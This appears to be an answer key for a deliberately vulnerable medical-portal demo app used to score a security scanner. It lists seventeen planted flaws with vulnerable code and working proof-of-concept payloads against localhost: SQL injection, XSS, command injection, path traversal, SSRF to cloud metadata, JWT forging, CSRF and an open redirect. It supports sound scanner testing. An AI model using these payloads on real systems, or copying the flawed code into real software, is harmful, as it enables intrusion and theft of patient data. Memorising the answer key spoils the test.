# MedPortal — Ground Truth Vulnerability Map (v2)

This is the complete list of **intentional vulnerabilities** planted in the demo app.
Use this to score V-8 Scanner results: every finding should map to one of these,
and every vuln here should be detected.

---

## Scoring Summary

| # | Vuln Type | Endpoint | Severity | Scanner Should Detect |
|---|-----------|----------|----------|-----------------------|
| 1 | SQL Injection | `POST /login` | Critical | sqli |
| 2 | SQL Injection | `GET /api/patients?sort=` | Critical | sqli |
| 3 | Reflected XSS | `GET /search?q=` | High | xss |
| 4 | Command Injection (RCE) | `GET /api/diagnostics?target=` | Critical | rce |
| 5 | Path Traversal (LFI) | `GET /api/reports?file=` | High | lfi |
| 6 | SSRF | `GET /api/proxy?url=` | High | ssrf |
| 7 | IDOR | `GET /api/records/<id>` | High | idor |
| 8 | JWT alg:none | Cookie `session_token` | Critical | jwt |
| 9 | JWT weak secret | Cookie `session_token` | High | jwt |
| 10 | Broken Access Control | `GET /admin` | High | bac |
| 11 | CSRF (settings) | `POST /settings` | Medium | csrf |
| 12 | CSRF (register) | `POST /register` | Medium | csrf |
| 13 | CSRF (login) | `POST /login` | Low | csrf |
| 14 | Open Redirect | `GET /goto?url=` | Medium | open_redirect |
| 15 | Info Disclosure | `GET /api/debug` | High | info_disclosure |
| 16 | Weak Password Hashing (MD5) | DB storage | Medium | — (manual) |
| 17 | Missing Security Headers | All responses | Low | fingerprinter |

**Total: 17 vulnerabilities (13 scanner-detectable)**

---

## What Changed From v1 (SecureVault → MedPortal)

| Aspect | v1 (SecureVault) | v2 (MedPortal) |
|--------|-----------------|----------------|
| **Theme** | Password vault / file manager | Medical patient portal |
| **SQLi #1 location** | `POST /login` (WHERE `=`) | `POST /login` (WHERE `=`, same pattern) |
| **SQLi #2 location** | `GET /api/users?id=` (WHERE `=`) | `GET /api/patients?sort=&dept=` (ORDER BY + WHERE LIKE) |
| **XSS endpoint** | `/search?q=` | `/search?q=` (same pattern, medical context) |
| **RCE command** | `ping -c 1 {host}` | `nslookup {target}` / `tracert {target}` (dual tool, different binary) |
| **LFI endpoint** | `/download?file=` | `/api/reports?file=` |
| **SSRF endpoint** | `/api/fetch?url=` | `/api/proxy?url=` |
| **IDOR endpoint** | `/api/profile/<id>` | `/api/records/<id>` (medical records — SSN, insurance, MRN) |
| **JWT cookie name** | `token` | `session_token` |
| **JWT secret** | `supersecretkey123` | `m3dp0rt4l_k3y!@#` |
| **Open Redirect** | `/redirect?url=` | `/goto?url=` |
| **Debug endpoint** | `/api/debug` (basic) | `/api/debug` (expanded — includes internal services) |
| **Password storage** | Plaintext | MD5 hash (still weak, different detection) |
| **DB name** | `securevault.db` | `medportal.db` |
| **Users** | admin, john_doe, jane_smith, bob_wilson | dr_admin, patient_jones, patient_lee, nurse_chen, dr_patel |
| **Port** | 5002 | 5002 (same) |

---

## Detailed Breakdown

### 1. SQL Injection — Login (`POST /login`)

**File:** `app.py` line ~83
```python
pw_hash = hashlib.md5(password.encode()).hexdigest()
query = f"SELECT * FROM patients WHERE username = '{username}' AND password_hash = '{pw_hash}'"
cursor.execute(query)
```

**Proof:**
```bash
# Injection via username field (password is hashed but username is not!)
curl -X POST http://localhost:5002/login \
  -d "username=dr_admin' OR '1'='1'--&password=anything"
```
Bypasses authentication. The `username` field is directly interpolated into SQL (even though the password is MD5-hashed before interpolation, the hash itself is also injectable via crafted input).

**Impact:** Full authentication bypass. Attacker can log in as any user including admin.

---

### 2. SQL Injection — API Patients (`GET /api/patients?sort=&dept=`)

**File:** `app.py` line ~246
```python
query = f"SELECT id, username, email, role, department FROM patients WHERE department = '{dept}' ORDER BY {sort_col}"
# or:
query = f"SELECT id, username, email, role, department FROM patients ORDER BY {sort_col}"
```

**Proof:**
```bash
# Error-based via ORDER BY
curl "http://localhost:5002/api/patients?sort=1;SELECT+sql+FROM+sqlite_master--"

# Injection via dept parameter (WHERE clause)
curl "http://localhost:5002/api/patients?dept=cardiology'+UNION+SELECT+id,username,password_hash,email,department+FROM+patients--"

# Boolean-based blind via sort
curl "http://localhost:5002/api/patients?sort=CASE+WHEN+(SELECT+1)=1+THEN+id+ELSE+username+END"
```

**Impact:** Read entire database. Different injection point (ORDER BY / WHERE) requires different exploitation techniques than v1.

---

### 3. Reflected XSS — Doctor Search (`GET /search?q=`)

**File:** `templates/search.html` lines 20, 32
```html
<h3>Results for: {{ query | safe }}</h3>
<p class="no-results">No doctors found matching "{{ query | safe }}"</p>
```
The `| safe` filter tells Jinja2 to NOT escape the output.

**Proof:**
```bash
# In browser:
http://localhost:5002/search?q=<script>alert(document.cookie)</script>

# Via curl:
curl "http://localhost:5002/search?q=<img+src=x+onerror=alert(1)>"
```

**Impact:** Steal session cookies (JWT token), redirect users, deface page.

---

### 4. Remote Code Execution — Diagnostics (`GET /api/diagnostics?target=`)

**File:** `app.py` line ~302
```python
cmd = f"{tool} {target}"
result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
```

**Proof:**
```bash
# Read system files
curl "http://localhost:5002/api/diagnostics?target=localhost+%26+type+C:\Windows\System32\drivers\etc\hosts"

# Command chaining (Windows)
curl "http://localhost:5002/api/diagnostics?target=localhost+%26+whoami"

# Inject into the tool parameter too!
curl "http://localhost:5002/api/diagnostics?tool=whoami+%23&target=ignored"
```

**Impact:** CRITICAL — Full server compromise. Execute any OS command. Note: **two** injection points (`target` AND `tool` parameters).

---

### 5. Path Traversal / LFI — Lab Reports (`GET /api/reports?file=`)

**File:** `app.py` line ~315-325
```python
report_path = os.path.join('reports', report_name)
try:
    return send_file(report_path)
except:
    with open(report_name, 'r') as f:
        content = f.read()
```

**Proof:**
```bash
# Read application source code via fallback
curl "http://localhost:5002/api/reports?file=app.py"

# Read config with secrets
curl "http://localhost:5002/api/reports?file=config.py"

# Path traversal
curl "http://localhost:5002/api/reports?file=../app.py"

# Windows system files
curl "http://localhost:5002/api/reports?file=C:\Windows\System32\drivers\etc\hosts"
```

**Impact:** Read any file on the server: source code, credentials, config files.

---

### 6. SSRF — Proxy (`GET /api/proxy?url=`)

**File:** `app.py` line ~271
```python
resp = requests.get(target, timeout=5, allow_redirects=True)
```

**Proof:**
```bash
# Access internal services
curl "http://localhost:5002/api/proxy?url=http://127.0.0.1:5002/api/debug"

# Cloud metadata (on AWS/GCP)
curl "http://localhost:5002/api/proxy?url=http://169.254.169.254/latest/meta-data/"

# Internal service enumeration
curl "http://localhost:5002/api/proxy?url=http://127.0.0.1:6379"
```

**Impact:** Access internal services, read cloud credentials, scan internal network.

---

### 7. IDOR — Patient Records (`GET /api/records/<id>`)

**File:** `app.py` line ~260
```python
@login_required
def api_records(patient_id):
    # NO CHECK if current user owns these records
    cursor.execute("SELECT * FROM patients WHERE id = ?", (patient_id,))
    return jsonify({
        "insurance_id": patient['insurance_id'],  # LEAKED
        "ssn": patient['ssn'],                    # LEAKED
        "medical_record": patient['medical_record'] # LEAKED
    })
```

**Proof:**
```bash
# Login as any patient, then iterate IDs:
curl http://localhost:5002/api/records/1 -b "session_token=YOUR_JWT"
curl http://localhost:5002/api/records/2 -b "session_token=YOUR_JWT"
curl http://localhost:5002/api/records/3 -b "session_token=YOUR_JWT"
# Returns SSN, insurance ID, medical records for every patient
```

**Impact:** Any authenticated user can access any patient's medical records, SSN, and insurance information.

---

### 8. JWT Algorithm None — Token Validation

**File:** `app.py` line ~43
```python
payload = jwt.decode(token, config.SECRET_KEY, algorithms=["HS256", "none"])
```

**Proof:**
```python
import jwt
token = jwt.encode({"user_id": 1, "username": "dr_admin", "role": "admin", "dept": "administration"},
                   key="", algorithm="none")
# Send: Cookie: session_token=<forged_token>
```

**Impact:** Forge authentication tokens for any user including admin. No key needed.

---

### 9. JWT Weak Secret — Token Signing

**File:** `config.py` line 4
```python
SECRET_KEY = "m3dp0rt4l_k3y!@#"
```

**Impact:** Brute-forceable secret allows forging any JWT token.

---

### 10. Broken Access Control — Admin Panel (`GET /admin`)

**File:** `app.py` line ~198
```python
@login_required
def admin():
    # VULNERABLE: Only checks if user exists, not if they are admin
    # Missing: if user['role'] != 'admin': abort(403)
    cursor.execute("SELECT id, username, email, role, department, full_name FROM patients")
```

**Proof:**
```bash
# Login as patient_jones, then access admin:
curl http://localhost:5002/admin -b "session_token=PATIENT_JWT"
# Returns full user list — no role check
```

**Impact:** Any authenticated user can access the admin panel and view all user accounts.

---

### 11. CSRF — Settings (`POST /settings`)

**File:** `app.py` line ~215
No CSRF token validation on the settings form.

**Proof:**
```html
<form action="http://localhost:5002/settings" method="POST" id="f">
  <input name="email" value="attacker@evil.com">
  <input name="phone" value="555-HACKED">
</form>
<script>document.getElementById('f').submit()</script>
```

**Impact:** Change any logged-in user's email and phone without their knowledge.

---

### 12. CSRF — Registration (`POST /register`)

No CSRF token on the registration form.

**Impact:** Low — attacker can create accounts on behalf of victims.

---

### 13. CSRF — Login (`POST /login`)

No CSRF token. Enables login CSRF (force victim to authenticate as attacker's account).

**Impact:** Low — session fixation variant.

---

### 14. Open Redirect (`GET /goto?url=`)

**File:** `app.py` line ~332
```python
dest = request.args.get('url', '/')
return redirect(dest)
```

**Proof:**
```bash
curl -v "http://localhost:5002/goto?url=https://evil.com"
# Response: 302 Location: https://evil.com
```

**Impact:** Phishing via trusted domain.

---

### 15. Information Disclosure — Debug Endpoint (`GET /api/debug`)

**File:** `app.py` line ~345
```python
return jsonify({
    "jwt_secret": config.SECRET_KEY[:12] + "...",
    "db_path": config.DATABASE,
    "environment": dict(os.environ),
    "internal_services": {
        "db": "sqlite:///...", "cache": "redis://...", "queue": "amqp://..."
    }
})
```

**Impact:** Leaks JWT secret prefix, database path, all env vars, and internal service URLs.

---

### 16. Weak Password Hashing (MD5)

**File:** `database.py`, `app.py` register route
```python
pw_hash = hashlib.md5(password.encode()).hexdigest()
```

Passwords hashed with MD5 — trivially reversible with rainbow tables.

**Impact:** Combined with SQLi (#1, #2), attacker gets all password hashes that are trivially crackable.

---

### 17. Missing Security Headers

All responses lack:
- `Content-Security-Policy`
- `X-Content-Type-Options`
- `X-Frame-Options`
- `Strict-Transport-Security`
- `Referrer-Policy`
- `Permissions-Policy`

**Impact:** Enables clickjacking, MIME sniffing, no XSS mitigation layer.

---

## Key Differences for Scanner Testing

1. **Different endpoint paths** — scanner must discover `/api/patients`, `/api/records/<id>`, `/api/proxy`, `/api/diagnostics`, `/api/reports`, `/goto`
2. **Different parameter names** — `sort`, `dept`, `target`, `tool`, `file` instead of `id`, `host`, `url`
3. **Different cookie name** — `session_token` instead of `token`
4. **Different JWT secret** — `m3dp0rt4l_k3y!@#` instead of `supersecretkey123`
5. **Different user credentials** — `dr_admin/admin2024`, `patient_jones/jones123`, etc.
6. **SQL injection via ORDER BY** — requires different detection than WHERE clause injection
7. **RCE via dual parameters** — both `target` AND `tool` are injectable
8. **MD5 passwords** — different from plaintext (harder to detect statically)
9. **More API endpoints** — `/api/appointments`, `/api/messages` expand crawl surface
